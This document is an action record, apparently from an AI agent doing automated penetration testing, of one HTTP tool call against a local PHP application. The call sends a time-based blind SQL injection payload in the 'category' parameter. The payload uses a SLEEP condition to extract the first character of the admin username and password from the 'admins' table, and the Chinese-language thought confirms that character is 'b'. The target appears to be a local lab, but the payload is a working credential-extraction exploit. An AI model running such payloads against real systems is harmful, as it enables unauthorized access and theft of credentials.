# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 确认首字符是否为b(98)以完成第1字符提取

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则首字符为b(98), 否则为a(97)","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"GET\", \"query-params\": \"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),1,1))=98,SLEEP(3),0)-- -\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 20, \"url\": \"http://127.0.0.1:32843/index.php\"}","human_readable_thought":"确认首字符是否为b(98)以完成第1字符提取","identifier":"sqli_time_blind_char1_confirm_b","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

